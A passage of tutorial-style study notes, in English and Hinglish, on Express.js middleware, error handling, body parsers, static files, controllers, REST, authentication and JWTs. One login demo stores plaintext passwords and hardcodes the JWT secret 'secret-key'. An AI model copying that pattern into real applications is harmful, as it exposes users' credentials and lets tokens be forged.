    res.status(401).json({ error: 'Invalid token' });
  }
}

const requireRole = (...roles) => (req, res, next) =>
  roles.includes(req.user?.role) ? next() : res.status(403).json({ error: 'Forbidden' });

module.exports = { requireLogin, requireRole };
routes/products.js: public, with its own small logger

const express = require('express');
const router = express.Router();

// Router-level: runs for every /api/products/* request, nowhere else
router.use((req, res, next) => {
  console.log(`[products] ${req.method} ${req.originalUrl}`);
  next();
});

router.get('/', (req, res) => res.json([{ id: 1, name: 'Shoes' }]));
router.get('/:id', (req, res) => res.json({ id: req.params.id, name: 'Shoes' }));

module.exports = router;
routes/admin.js: every route protected in one line

const express = require('express');
const { requireLogin, requireRole } = require('../middleware/auth');
const router = express.Router();

// Router-level: login + admin role for EVERY route below
router.use(requireLogin, requireRole('admin'));

router.get('/stats', (req, res) => res.json({ users: 1200, orders: 5400 }));
router.delete('/users/:id', (req, res) => res.status(204).end());

module.exports = router;
app.js

const express = require('express');
const app = express();

app.use(express.json());                              // app-level: everyone

app.use('/api/products', require('./routes/products'));   // public
app.use('/admin', require('./routes/admin'));             // protected by its own router middleware

app.use((err, req, res, next) => {                    // app-level error handler, last
  res.status(500).json({ error: 'Something went wrong' });
});

app.listen(3000);


Three ways to attach middleware inside a router
// a) Every route in the router
router.use(requireLogin);

// b) Only routes under a sub-path
router.use('/reports', requireRole('manager'));

// c) A single route
router.post('/', validate(productSchema), createProduct);

You can also group the methods of one path with router.route():

router.route('/:id')
  .get(getProduct)
  .patch(requireLogin, updateProduct)
  .delete(requireLogin, requireRole('admin'), deleteProduct);
5. router.param(): middleware for a route parameter

Runs once per request whenever a route in this router has that parameter. It's great for loading a resource in one place:



router.param('id', async (req, res, next, id) => {
  try {
    const product = await db.findProduct(id);
    if (!product) return res.status(404).json({ error: 'Product not found' });
    req.product = product;   // every :id route can use it
    next();
  } catch (err) {
    next(err);
  }
});

router.get('/:id', (req, res) => res.json(req.product));
router.patch('/:id', (req, res) => { /* update req.product */ });
router.delete('/:id', (req, res) => { /* delete req.product */ });



No repeated "find it or return 404" code in every handler.

6. Paths inside a router

A router sees URLs relative to where it's mounted:

app.use('/api/products', router);

router.get('/:id', (req, res) => {
  // Request: GET /api/products/7?sort=price
  req.originalUrl;   // '/api/products/7?sort=price'  (full URL)
  req.baseUrl;       // '/api/products'               (where the router is mounted)
  req.path;          // '/7'                          (path inside the router)
});

So inside routes/products.js you write router.get('/:id'), not router.get('/api/products/:id'). That also makes the router reusable, for example mounting the same router at /api/v1/products and /api/v2/products.

7. Common pitfalls 🏆

a) Middleware after the routes doesn't protect them

router.get('/stats', getStats);    // ❌ registered first → runs without auth
router.use(requireLogin);          // only protects routes added AFTER this line

Order matters inside a router exactly as it does in the app.

b) Parent params aren't visible by default

app.use('/users/:userId/orders', ordersRouter);

ordersRouter.get('/', (req, res) => {
  req.params.userId;   // ❌ undefined
});

Fix: create the router with mergeParams:

const ordersRouter = express.Router({ mergeParams: true });
ordersRouter.get('/', (req, res) => {
  req.params.userId;   // ✅ '42'
});

c) Mounting a router at / makes its router.use() run for many requests

app.use('/', adminRouter);   // adminRouter.use(requireLogin) now runs for EVERY request
                             // that reaches this point, including public pages

Mount each router at its own prefix (/admin) so its middleware stays scoped.

d) Leaving a router early
next('router') skips the rest of the current router and continues with whatever comes after it in the app. That's useful for "if not an admin, fall through to the normal page" logic.
```

# Error-handling middleware?
Error-handling middleware is special Express middleware with the signature (err, req, res, next)  used to catch and handle errors that occur during the request-response cycle.

Error-handling middleware has 4 parameters:
(err, req, res, next)
```js
const express = require("express");

const app = express();

app.get("/users", (req, res, next) => {
  try {
    throw new Error("Database failed");
  } catch (error) {
    next(error);
  }
});

// Error-handling middleware
app.use((err, req, res, next) => {
  console.log(err.message);

  res.status(500).json({
    message: "Something went wrong"
  });
});

app.listen(3000);


error-handling middleware is a special middleware with four parameters, (err, req, res, next), that Express runs only when something goes wrong. It's the one central place where every error in your app gets turned into a proper HTTP response.

app.use((err, req, res, next) => {
  console.error(err);
  res.status(err.statusCode || 500).json({ error: err.message });
});
1. How Express recognises it

Express checks the function's number of declared parameters (fn.length):

Parameters	Express treats it as
(req, res, next): 3	Normal middleware, runs on the normal path
(err, req, res, next): 4	Error handler, runs only when there's an error

So you must write all four, even if you never use next:

app.use((err, req, res) => { ... });         // ❌ 3 params → treated as normal middleware
app.use((err, req, res, next) => { ... });   // ✅ error handler
2. How errors reach it

Once an error is raised, Express skips every normal middleware and route and jumps to the next error handler:

Request ──► [json] ──► [auth] ──► [route]  💥 error
                                     │
          (normal middleware skipped) │
                                     ▼
                              [error handler] ──► 500 JSON response

Three ways an error gets there:

a) Throwing synchronously: Express catches it automatically

app.get('/sync', (req, res) => {
  throw new Error('Boom');   // ✅ goes to the error handler
});

b) Calling next(err): the explicit way

app.get('/users/:id', (req, res, next) => {
  db.findUser(req.params.id, (err, user) => {
    if (err) return next(err);   // ✅ callback errors must be passed manually
    res.json(user);
  });
});

c) Async functions and promises: depends on the Express version

app.get('/users/:id', async (req, res) => {
  const user = await db.findUser(req.params.id);   // suppose this rejects
  res.json(user);
});
Express 5	Express 4
✅ A rejected promise is passed to next(err) automatically	❌ Not caught: the request hangs and you get an unhandledRejection

In Express 4 you need try/catch or a small wrapper:

const asyncHandler = (fn) => (req, res, next) =>
  Promise.resolve(fn(req, res, next)).catch(next);

app.get('/users/:id', asyncHandler(async (req, res) => {
  const user = await db.findUser(req.params.id);
  res.json(user);
}));

⚠️ An error thrown inside a setTimeout or plain callback is never caught by Express in either version, because by then Express's code is no longer on the call stack. Pass it with next(err).

3. Where to put it

After all routes and the 404 handler. It's the last thing registered:

app.use(express.json());
app.use('/api/users', usersRouter);
app.use('/api/orders', ordersRouter);

app.use(notFound);       // 404: no route matched (a NORMAL middleware, 3 params)
app.use(errorHandler);   // errors: 4 params, always last

404 is not an error handler. "No route matched" isn't an exception: Express simply reaches the end of the chain. So the 404 handler is a normal middleware placed after the routes:

function notFound(req, res, next) {
  res.status(404).json({ error: `Route ${req.method} ${req.originalUrl} not found` });
}

Alternatively it can create an error and pass it on: next(new AppError('Not found', 404)).

4. Custom error classes: give errors a status code

A plain Error doesn't say whether it should be a 400, 404 or 500. A small class fixes that:

// errors/AppError.js
class AppError extends Error {
  constructor(message, statusCode = 500, code = 'INTERNAL_ERROR') {
    super(message);
    this.name = 'AppError';
    this.statusCode = statusCode;
    this.code = code;
    this.isOperational = true;   // an expected error, safe to show to the client
  }
}

module.exports = AppError;
const AppError = require('./errors/AppError');

app.get('/products/:id', async (req, res) => {
  const product = await db.findProduct(req.params.id);
  if (!product) throw new AppError('Product not found', 404, 'NOT_FOUND');
  res.json(product);
});

app.post('/orders', async (req, res) => {
  if (!req.body.items?.length) throw new AppError('Order must contain items', 400, 'VALIDATION_ERROR');
  // ...
});

Route handlers just throw, and the central handler decides the response.


const message = err.isOperational ? err.message : 'Something went wrong';
6. A production-ready error handler



// middleware/errorHandler.js
const AppError = require('../errors/AppError');

function errorHandler(err, req, res, next) {
  // 1) Response already started (e.g. mid-stream) → let Express's default handler close the connection
  if (res.headersSent) return next(err);

  // 2) Translate known library errors into AppErrors
  if (err.type === 'entity.parse.failed') {
    err = new AppError('Invalid JSON in request body', 400, 'BAD_JSON');           // from express.json()
  } else if (err.name === 'JsonWebTokenError' || err.name === 'TokenExpiredError') {
    err = new AppError('Invalid or expired token', 401, 'UNAUTHORIZED');           // from jsonwebtoken
  } else if (err.code === 11000) {
    err = new AppError('A record with that value already exists', 409, 'DUPLICATE'); // MongoDB unique index
  } else if (err.name === 'ZodError') {
    err = Object.assign(new AppError('Validation failed', 422, 'VALIDATION_ERROR'), {
      details: err.issues,
    });
  }

  const statusCode = err.statusCode || 500;
  const isOperational = err.isOperational === true;

  // 3) Log: everything with context; server errors at error level
  const log = statusCode >= 500 ? console.error : console.warn;
  log({
    message: err.message,
    code: err.code,
    statusCode,
    method: req.method,
    url: req.originalUrl,
    stack: statusCode >= 500 ? err.stack : undefined,
  });

  // 4) Respond: safe message for clients, details only in development
  res.status(statusCode).json({
    error: {
      code: err.code || 'INTERNAL_ERROR',
      message: isOperational ? err.message : 'Something went wrong',
      ...(err.details && { details: err.details }),
      ...(process.env.NODE_ENV !== 'production' && { stack: err.stack }),
    },
  });
}

module.exports = errorHandler;


What this gives you:

Consistent format: every error looks like { error: { code, message } }, so the frontend handles it in one place.
No leaks: in production, a bug returns “Something went wrong”, not your stack trace, file paths or SQL.
The headersSent check: if part of the response was already sent, you can’t send a new status code, so Express’s built-in handler closes the connection.
7. Several error handlers in a chain
Error handlers can pass the error on with next(err), just as normal middleware calls next():

app.use(logErrors);      // 1. log to a monitoring service, then pass on
app.use(clientErrors);   // 2. handle a specific type, or pass on
app.use(errorHandler);   // 3. final catch-all

function logErrors(err, req, res, next) {
  monitoring.capture(err);   // e.g. Sentry
  next(err);                 // continue to the next error handler
}

function clientErrors(err, req, res, next) {
  if (req.xhr) return res.status(500).json({ error: 'Request failed' });
  next(err);
}
Calling next() without the error inside an error handler would switch back to normal middleware, which is rarely what you want.

You can also scope an error handler to a router: adminRouter.use(adminErrorHandler) handles errors from admin routes only.

8. If you don’t write one
Express has a built-in default error handler. It sends a 500 with an HTML page, includes the stack trace when NODE_ENV isn’t production, and returns plain HTML, which isn’t ideal for a JSON API. That’s why real APIs always add their own.

9. Errors Express can’t catch
Some errors happen outside any request, so middleware never sees them. Process-level handlers are the last line of defence:

process.on('unhandledRejection', (reason) => {
  console.error('Unhandled rejection:', reason);
  throw reason;   // turn it into an uncaughtException
});

process.on('uncaughtException', (err) => {
  console.error('Uncaught exception:', err);
  process.exit(1);   // the app's state can't be trusted; let PM2/Docker restart it
});
```



# What is express.urlencoded() 
express.urlencoded() is built-in Express middleware used to parse application/x-www-form-urlencoded request bodies and make the parsed data available through req.body.
```js


express.urlencoded() is built-in middleware that reads request bodies sent as application/x-www-form-urlencoded, the default format of HTML forms, and puts the parsed data on req.body.

app.use(express.urlencoded({ extended: true }));

app.post('/login', (req, res) => {
  console.log(req.body);   // { email: 'vipin@example.com', password: 'secret123' }
});


What “URL-encoded” data looks like
When a browser submits a normal form:

<form action="/login" method="POST">
  <input name="email" value="vipin@example.com">
  <input name="password" type="password" value="p@ss word">
  <button>Login</button>
</form>
it sends this request:

POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=vipin%40example.com&password=p%40ss+word


The body has the same format as a query string:

key=value pairs joined with &
special characters are percent-encoded (@ → %40)
spaces become + (or %20)

Express doesn't understand that body on its own. Without the middleware, req.body is undefined (Express 5) or {} (Express 4). express.urlencoded() reads the body stream, decodes it, and gives you a plain object.



// Sending URL-encoded data from JavaScript
await fetch('/login', {
  method: 'POST',
  body: new URLSearchParams({ email: 'vipin@example.com', password: 'secret123' }),
  // the Content-Type header is set automatically for URLSearchParams
});


// Body: user[name]=vipin&user[city]=Indore&skills[]=js&skills[]=node

// extended: false
// { 'user[name]': 'vipin', 'user[city]': 'Indore', 'skills[]': ['js', 'node'] }

// extended: true
// { user: { name: 'vipin', city: 'Indore' }, skills: ['js', 'node'] }



A form that produces nested data:

<input name="user[name]">
<input name="user[city]">
<input type="checkbox" name="skills[]" value="js">
<input type="checkbox" name="skills[]" value="node">
Which to choose: use extended: true if your forms send nested fields; otherwise extended: false is simpler and stricter. In Express 4, leaving extended unset prints a deprecation warning, so always set it explicitly.

4. Other options
app.use(express.urlencoded({
  extended: true,
  limit: '100kb',          // maximum body size (default '100kb'); bigger → 413 Payload Too Large
  parameterLimit: 1000,    // maximum number of fields (default 1000); more → 413
  type: 'application/x-www-form-urlencoded',   // which Content-Type to parse (default)
  inflate: true,           // accept gzip/deflate-compressed bodies (default true)
}));



Every value is a string

// Body: age=25&subscribed=true
req.body;   // { age: '25', subscribed: 'true' }

const age = Number(req.body.age);
const subscribed = req.body.subscribed === 'true';

Unchecked checkboxes aren't sent at all, so a missing key means "unchecked":

const subscribed = req.body.subscribed === 'on';   // a checkbox without value="" sends 'on'

b) It only parses matching requests
If the Content-Type isn't URL-encoded, the middleware skips the request and calls next(), leaving req.body for another parser. That's why apps register both:

app.use(express.json());                          // JSON from fetch/axios
app.use(express.urlencoded({ extended: true }));  // HTML forms

Each one only touches requests with its own content type.

c) Order matters
The middleware must be registered before the routes that read req.body.



const express = require('express');
const app = express();

app.use(express.urlencoded({ extended: true }));

app.get('/signup', (req, res) => {
  res.send(`
    <form method="POST" action="/signup">
      <input name="name" placeholder="Name">
      <input name="address[city]" placeholder="City">
      <label><input type="checkbox" name="interests[]" value="node"> Node</label>
      <label><input type="checkbox" name="interests[]" value="react"> React</label>
      <label><input type="checkbox" name="newsletter"> Newsletter</label>
      <button>Sign up</button>
    </form>
  `);
});

app.post('/signup', (req, res) => {
  const { name, address = {}, interests = [], newsletter } = req.body;

  if (!name?.trim()) return res.status(400).send('Name is required');

  res.json({
    name: name.trim(),
    city: address.city,
    interests,                          // ['node', 'react']
    newsletter: newsletter === 'on',    // checkbox → boolean
  });
});

app.listen(3000);



```


```js
express.json() vs express.urlencoded()

Ek line mein: dono request body padhke req.body banate hain. Farak yeh hai ki kaunsa format padhte hain:

express.json() → JSON body (Content-Type: application/json): React/axios/fetch, mobile apps
express.urlencoded() → form body (Content-Type: application/x-www-form-urlencoded): HTML <form>
1. Same data, do alag format 📦

User ka data: naam Vinay, age 25, skills js aur node.

JSON body (express.json() padhta hai):

POST /users
Content-Type: application/json

{ "name": "Vinay", "age": 25, "skills": ["js", "node"], "active": true }

URL-encoded body (express.urlencoded() padhta hai):

POST /users
Content-Type: application/x-www-form-urlencoded

name=Vinay&age=25&skills=js&skills=node&active=true

req.body mein kya aata hai:

// express.json()
{ name: 'Vinay', age: 25, skills: ['js', 'node'], active: true }
//                     ↑ number ✅               ↑ boolean ✅

// express.urlencoded()
{ name: 'Vinay', age: '25', skills: ['js', 'node'], active: 'true' }
//                     ↑ STRING ⚠️                  ↑ STRING ⚠️

Sabse bada farak yahi hai: JSON mein types bachte hain (number, boolean, null). Form data mein sab kuch string hota hai.





// React → JSON
await fetch('/api/users', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },   // ⚠️ yeh header zaroori
  body: JSON.stringify({ name: 'Vinay', age: 25 }),
});

// React → URL-encoded
await fetch('/api/users', {
  method: 'POST',
  body: new URLSearchParams({ name: 'Vinay', age: '25' }),   // header khud lag jaata hai
});



Dono saath lagao (common setup)
const express = require('express');
const app = express();

app.use(express.json());                          // JSON requests ke liye
app.use(express.urlencoded({ extended: true }));  // form requests ke liye

app.post('/users', (req, res) => {
  res.json(req.body);   // dono format yahan same route pe kaam karenge
});

Yeh clash nahi karte: har middleware Content-Type check karta hai. Apna format nahi hai to chupchaap skip karke next() kar deta hai.



galat JSON

POST /users
Content-Type: application/json

{ name: 'Vinay' }        ← keys quote mein nahi, single quotes → invalid JSON
express.json() 400 error dega (SyntaxError, err.type === 'entity.parse.failed'). Isse error handler mein pakdo:

app.use((err, req, res, next) => {
  if (err.type === 'entity.parse.failed') return res.status(400).json({ error: 'Invalid JSON' });
  next(err);
});
Bug 3: form ki string ko number samajhna

// urlencoded se aaya: { age: '25', qty: '2' }
const total = req.body.qty * price;    // '2' * 499 = 998 (JS ne convert kiya, lucky)
const sum = req.body.qty + 1;          // ❌ '21' (string jud gayi!)
const sum2 = Number(req.body.qty) + 1; // ✅ 3
6. Kab kaunsa?
REST API bana rahe ho (React / mobile frontend)?   → express.json()  ✅ (zyada tar cases)
HTML <form> seedha server pe submit ho raha hai?   → express.urlencoded({ extended: true })
Dono type ke clients hain?                         → dono lagao
File upload?                                       → multer (dono kaam nahi aayenge)
Webhook signature verify karna hai (raw bytes)?    → express.raw()
```


```js
express.static() kya hai?
Ek line mein: express.static() ek built-in middleware hai jo ek folder ki files (HTML, CSS, JS, images, fonts, videos) ko seedha browser ko serve karta hai, bina har file ke liye alag route likhe.

app.use(express.static('public'));
public/
├── index.html      →  http://localhost:3000/  (ya /index.html)
├── style.css       →  http://localhost:3000/style.css
├── app.js          →  http://localhost:3000/app.js
└── images/
    └── logo.png    →  http://localhost:3000/images/logo.png
“Static” matlab: file jaisi hai waisi bhejni hai. Server use badalta nahi, na koi code chalata hai. Har user ko same file milti hai.

1. Bina express.static ke kya karna padta? 😩
// ❌ Har file ke liye ek route
app.get('/style.css', (req, res) => res.sendFile(path.join(__dirname, 'public/style.css')));
app.get('/app.js', (req, res) => res.sendFile(path.join(__dirname, 'public/app.js')));
app.get('/images/logo.png', (req, res) => res.sendFile(path.join(__dirname, 'public/images/logo.png')));
// ... 500 images ke liye 500 routes? 🤯

// ✅ Ek line
app.use(express.static(path.join(__dirname, 'public')));
2. Andar kaise kaam karta hai? 🔍
Request: GET /images/logo.png
   │
   ▼
express.static('public')
   1. URL path liya           → '/images/logo.png'
   2. Folder ke saath joda    → C:\app\public\images\logo.png
   3. File hai? ──── nahi ──► next() → aage ke routes (ya 404)
   │ haan
   ▼
   4. Content-Type set kiya  → 'image/png' (extension se)
   5. Cache headers           → ETag, Last-Modified, Cache-Control
   6. File STREAM ki          → res ko (memory mein poori nahi)  ✅
Sirf GET aur HEAD requests sambhalta hai
File nahi mili to next(), aur request aage ke routes pe jaati hai (error nahi)
File stream hoti hai (stream topic!), to badi video bhi memory nahi khaati
Video ke liye Range requests (beech se play karna, 206 Partial Content) khud support karta hai
Browser ke paas same file pehle se hai, to 304 Not Modified bhejta hai (bandwidth bachti hai)
3. ⚠️ Path hamesha __dirname se
app.use(express.static('public'));                          // ⚠️ cwd ke hisaab se: kahin aur se chalaya to toot jaayega
app.use(express.static(path.join(__dirname, 'public')));    // ✅ hamesha sahi
(Absolute vs relative aur cwd wala topic yaad hai? Yahi baat.)

4. URL prefix (virtual path) lagana
app.use('/static', express.static(path.join(__dirname, 'public')));
public/style.css      →  /static/style.css      ✅
public/style.css      →  /style.css             ❌ (ab prefix ke bina nahi milega)
Note: public folder ka naam URL mein nahi aata. URL folder ke andar se shuru hota hai.

❌ http://localhost:3000/public/style.css
✅ http://localhost:3000/style.css
5. Kai folders
app.use(express.static(path.join(__dirname, 'public')));
app.use(express.static(path.join(__dirname, 'uploads')));
app.use('/vendor', express.static(path.join(__dirname, 'node_modules/bootstrap/dist')));
GET /logo.png pe Express pehle public/ mein dhoondhega, wahan nahi mila to uploads/ mein. Order matter karta hai: same naam ki file do folders mein ho, to pehle wale folder ki milegi.

6. Options ⚙️
app.use(express.static(path.join(__dirname, 'public'), {
  index: 'index.html',     // folder URL (/) pe kaunsi file (false = band)
  maxAge: '1d',            // browser kitne din cache kare (Cache-Control)
  immutable: false,        // true = "yeh file kabhi nahi badlegi" (hashed files ke liye)
  etag: true,              // ETag header → 304 support
  lastModified: true,      // Last-Modified header
  dotfiles: 'ignore',      // .env, .git jaisi dot files: 'ignore' (default) | 'deny' | 'allow'
  extensions: ['html'],    // /about → about.html dhoondho
  fallthrough: true,       // file nahi mili → next() (false = seedha 404 error)
  redirect: true,          // /docs → /docs/ redirect (folder ke liye)
  setHeaders(res, filePath) {
    if (filePath.endsWith('.pdf')) res.setHeader('Content-Disposition', 'attachment');   // download karwao
  },
}));


Caching strategy (production pattern 🚀)
// Hashed files (Vite/webpack build: app.3f9a1c.js) → saal bhar cache, kyunki naam hi badal jaata hai
app.use('/assets', express.static(path.join(__dirname, 'dist/assets'), {
  maxAge: '1y',
  immutable: true,
}));

// index.html → cache mat karo, taaki naya deploy turant dikhe
app.use(express.static(path.join(__dirname, 'dist'), { maxAge: 0 }));







 React (Vite) app ko Express se serve karna ⭐
Aapke liye sabse useful pattern: React ka build Express se serve karo, aur API bhi wahi se.

npm run build
my-app/
├── client/dist/        ← React build (index.html + assets/)
└── server.js
const express = require('express');
const path = require('node:path');
const app = express();

app.use(express.json());

// 1️⃣ API routes PEHLE
app.get('/api/products', (req, res) => res.json([{ id: 1, name: 'Shoes' }]));

// 2️⃣ React ki static files
const dist = path.join(__dirname, 'client', 'dist');
app.use(express.static(dist));

// 3️⃣ SPA fallback: React Router ke routes (/dashboard, /profile) ke liye index.html
app.get(/^(?!\/api).*/, (req, res) => {        // /api ke alawa sab GET requests
  res.sendFile(path.join(dist, 'index.html'));
});

app.listen(3000);

```
# What is Controller ?
A controller is a layer that handles incoming HTTP requests, coordinates application logic or services, and sends the appropriate HTTP response to the client.

a controller is the function (or group of functions) that handles a request for a route. It reads the input from req, calls the business logic, and sends the response with res.
```js
// userController.js
"A controller is the layer that handles an incoming request for a route. It extracts data from req, like params, query and body, calls the service or model that holds the business logic, and returns the response with the right status code, or passes errors to next. It's the C in MVC, and keeping it separate from routes and services keeps the code organised and testable."


const getUsers = async (req, res) => {
  try {
    const users = await User.find();

    res.status(200).json(users);
  } catch (error) {
    res.status(500).json({
      message: "Something went wrong"
    });
  }
};

module.exports = { getUsers };
```

# What is Router kya hota hai?
Express Router is a mechanism for creating modular, mountable route handlers, allowing related routes and their middleware to be organized separately from the main Express application.
```js
const express = require("express");
const { getUsers } = require("./userController")

const router = express.Router();

// Paths here are RELATIVE to where the router is mounted ("/users" below)
router.get("/", getUsers);              // GET /users

router.get("/:id", (req, res) => {      // GET /users/:id
  res.send("Single user");
});
// Note: specific routes (e.g. "/me") must be defined BEFORE "/:id", otherwise "/:id" matches them first.

module.exports = router;

// server.js
const express = require("express");
const userRouter = require("./userRoutes");

const app = express();

app.use("/users", userRouter);

app.listen(3000);
```


"The service layer contains the business logic, separated from both HTTP handling and data access. Controllers deal with req and res, then call services; services apply the rules, like checking stock or calculating totals, and use models or repositories to talk to the database. Because services don't depend on Express, they can be reused from routes, jobs or scripts, and tested in isolation."
```js
What is the Service layer?
In one line: the service layer holds the app’s business logic: the rules and steps of what the app does. It sits between the controller (HTTP) and the model/repository (database).

Route → Controller → Service → Model / Repository → Database
        (HTTP)       (business rules)  (data access)
Example
// services/orderService.js: business logic, no req/res
const Order = require('../models/Order');
const Product = require('../models/Product');
const AppError = require('../errors/AppError');

exports.placeOrder = async (userId, productId, qty) => {
  const product = await Product.findById(productId);
  if (!product) throw new AppError('Product not found', 404);
  if (product.stock < qty) throw new AppError('Not enough stock', 409);   // business rule

  product.stock -= qty;                                                   // business rule
  await product.save();

  return Order.create({ userId, productId, qty, total: product.price * qty });
};
// controllers/orderController.js: only HTTP work
const orderService = require('../services/orderService');

exports.createOrder = async (req, res, next) => {
  try {
    const order = await orderService.placeOrder(req.user.id, req.body.productId, req.body.qty);
    res.status(201).json(order);
  } catch (err) {
    next(err);
  }
};
```

## REST & Auth

# What is   REST API
 (Representational State Transfer API)
REST API  (Representational State Transfer API) is an architectural style for designing web APIs where resources are identified by URLs and manipulated using standard HTTP methods such as GET, POST, PUT, PATCH, and DELETE.
**Statelessness**
Statelessness means each client request contains all the information necessary for the server to process it, so the server does not depend on stored client state from previous requests.

**Stateful**
Stateful architecture is one where the server maintains client-specific state between requests and uses that stored state to process subsequent requests.


# REST ke principles?
REST Principles
│
├── Client-Server Separation  
                             Client → UI / user interaction
                             Server → business logic / data
├── Stateless
├── Uniform Interface
├── Resource-Based
├── Representation
├── Cacheable
├── Layered System
└── Code-on-Demand (Optional)


# Authentication & Authorization
🔐 Authentication

Authentication is the process of verifying the identity of a user or client — basically, “Who are you?”

🛡️ Authorization

Authorization is the process of determining what an authenticated user is allowed to access or perform — basically, “What are you allowed to do?”


```Authentication verifies identity, while authorization determines the permissions or access rights of an authenticated identity.```

```js

Authentication (AuthN) = "Aap KAUN ho?" Identity verify karna
Authorization (AuthZ) = "Aap KYA kar sakte ho?" Permission check karna

Pehle authentication, phir authorization. Jab tak pata nahi aap kaun ho, tab tak yeh kaise batayein ki aapko kya allowed hai?


const express = require("express");
const jwt = require("jsonwebtoken");

const app = express();

app.use(express.json());

const users = [
  {
    id: 1,
    email: "priti@gmail.com",
    password: "123456",
    role: "admin"
  }
];

app.post("/login", (req, res) => {
  const { email, password } = req.body;

  const user = users.find(
    (user) =>
      user.email === email &&
      user.password === password
  );

  if (!user) {
    return res.status(401).json({
      message: "Invalid email or password"
    });
  }

  const token = jwt.sign(
    {
      id: user.id,
      role: user.role
    },
    "secret-key"
  );

  res.json({
    message: "Login successful",
    token
  });
});
```

```js
const authenticate = (req, res, next) => {
  const authHeader = req.headers.authorization;

  if (!authHeader) {
    return res.status(401).json({
      message: "Token required"
    });
  }

  const token = authHeader.split(" ")[1];

  try {
    const decoded = jwt.verify(token, "secret-key");

    req.user = decoded;

    next();
  } catch (error) {
    return res.status(401).json({
      message: "Invalid token"
    });
  }
};

// 🛡️Authorization  only can ascess an  Authorized  identity  
const isAdmin = (req, res, next) => {
  if (req.user.role !== "admin") {
    return res.status(403).json({
      message: "Access denied"
    });
  }

  next();
};

app.delete(
  "/users/:id",
  authenticate,
  isAdmin,
  (req, res) => {
    res.json({
      message: "User deleted"
    });
  }
);


Authorization ke types
Type	Matlab	Example
RBAC (Role-Based)	Role se permission	admin sab kar sakta hai, user sirf padh sakta hai
Permission-based	Har action ki alag permission	orders:read, orders:delete
Ownership	Sirf apna data	User sirf apna order dekh sakta hai, doosre ka nahi
ABAC (Attribute-Based)	Conditions se	"Manager sirf apne department ke reports dekh sake, office hours mein"


"Authentication verifies who the user is, for example with a password, OTP, OAuth login or a JWT, and its result is an identity like req.user. Authorization happens after that and decides what that identity is allowed to do, using roles, permissions or ownership rules. A failed authentication returns 401, which despite its name means unauthenticated, and a failed authorization returns 403 Forbidden. In Express I implement them as two middleware: one that verifies the token and attaches the user, and one, often a factory like authorize('admin'), that checks permissions. Beyond roles, I always check ownership on resource routes, so users can't access other users' data just by changing an ID in the URL."
```



```js
// 🪪 AUTHENTICATION: "kaun ho?"
function authenticate(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'Login required' });         // 401

  try {
    req.user = jwt.verify(token, process.env.JWT_SECRET);   // { id: 42, role: 'user' }
    next();
  } catch {
    res.status(401).json({ error: 'Invalid or expired token' });                // 401
  }
}

// 🚪 AUTHORIZATION: "kya kar sakte ho?"
const authorize = (...roles) => (req, res, next) => {
  if (!roles.includes(req.user.role)) {
    return res.status(403).json({ error: 'You do not have permission' });       // 403
  }
  next();
};

// Use: pehle authenticate, phir authorize
app.get('/profile', authenticate, getProfile);                          // koi bhi logged-in user
app.delete('/users/:id', authenticate, authorize('admin'), deleteUser); // sirf admin
```
# What is JWT kya hai?
JWT is a compact, URL-safe, digitally signed token used to securely transmit claims between Client and Server  and commonly used for stateless authentication and authorization in web applications.

xxxxx.yyyyy.zzzzz
  │      │      │
Header Payload Signature
jwt.sign() creates a digitally signed JWT containing claims, while jwt.verify() validates the token's signature and returns the decoded claims if the token is valid.
```js
{
  "alg": "HS256",
  "typ": "JWT"
}

Payload//user ki claims/information (id /name or email)
{
  "userId": 101,
  "role": "admin"
}

Signature
→ token  verify/authenticate karne ke liye

// code.js
const jwt = require("jsonwebtoken");
// jwt.sign(payload, secret)
const token = jwt.sign(
  {
    userId: 101,
    role: "admin"
  },
  "my-secret-key"
);

console.log(token);

//
  const decoded = jwt.verify(
      token,
      "my-secret-key"
    );

    req.user = decoded;
```



```js
JWT kya hai? Kyun hai? Kaise kaam karta hai?

Ek line mein: JWT (JSON Web Token) ek chhota, signed token (string) hai jo server login ke baad user ko deta hai. User har request mein yeh token bhejta hai, aur server sirf signature check karke jaan leta hai ki user kaun hai, bina database dekhe.

eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI0MiIsIm5hbWUiOiJWaW5heSIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzY2NDY0MDAwLCJleHAiOjE3NjY0NjQ5MDB9.Xk3f9...signature

Pronounce: "jot".

1. Analogy 🎫 (concert wristband)

Concert mein entry pe:

Gate pe aapka ticket + ID check hua (login: email + password)
Aapko ek wristband pehna diya gaya, jis pe official stamp / hologram hai (JWT + signature)
Andar har jagah (food stall, VIP area) staff sirf wristband dekhta hai. Woh baar baar gate pe phone karke nahi poochta ki "yeh banda asli hai?" (database check nahi)
Koi nakli wristband banaye, to hologram match nahi hoga (signature fail) ❌
Wristband pe likha hai: "valid till 11 PM" (exp, expiry) ⏰
2. Structure: 3 hisse, dots se jude 🧩
xxxxx.yyyyy.zzzzz
  │      │     │
HEADER PAYLOAD SIGNATURE
🅰️ Header: kaunsa algorithm
{ "alg": "HS256", "typ": "JWT" }

→ Base64URL → eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9

🅱️ Payload: data (claims)
{
  "sub": "42",              // subject: user ki ID
  "name": "Vinay",
  "role": "user",
  "iat": 1766464000,        // issued at: kab bana (seconds)
  "exp": 1766464900         // expiry: kab tak valid (15 min baad)
}

→ Base64URL → eyJzdWIiOiI0MiIs...



🅲 Signature: tamper-proof seal 🔏
HMACSHA256(
  base64url(header) + "." + base64url(payload),
  SECRET_KEY          ← sirf server ke paas
)

Yeh header + payload ka HMAC hai (crypto topic yaad hai?), aur sirf secret key wala hi bana sakta hai.

3. ⚠️ Sabse important baat: JWT ENCRYPTED nahi hai 🏆

Header aur payload sirf Base64URL encoded hain, aur koi bhi decode karke padh sakta hai:

const payload = token.split('.')[1];
JSON.parse(Buffer.from(payload, 'base64url').toString());
// { sub: '42', name: 'Vinay', role: 'user', ... }   ← bina secret ke padh liya!

(jwt.io pe bhi paste karke dekh sakte ho.)

Signature data ko CHHUPATA nahi, sirf BADALNE se bachata hai.

✅ Padh sakte ho      → koi bhi
❌ Badal nahi sakte   → badla to signature match nahi hoga

👉 Payload mein password, card number, Aadhaar, ya koi bhi secret kabhi mat daalo.

Tamper karke dekho: hacker ne payload mein "role": "user" ko "role": "admin" kar diya:

Naya payload + PURANA signature
Server: HMAC(header + naya payload, SECRET) = abc999...
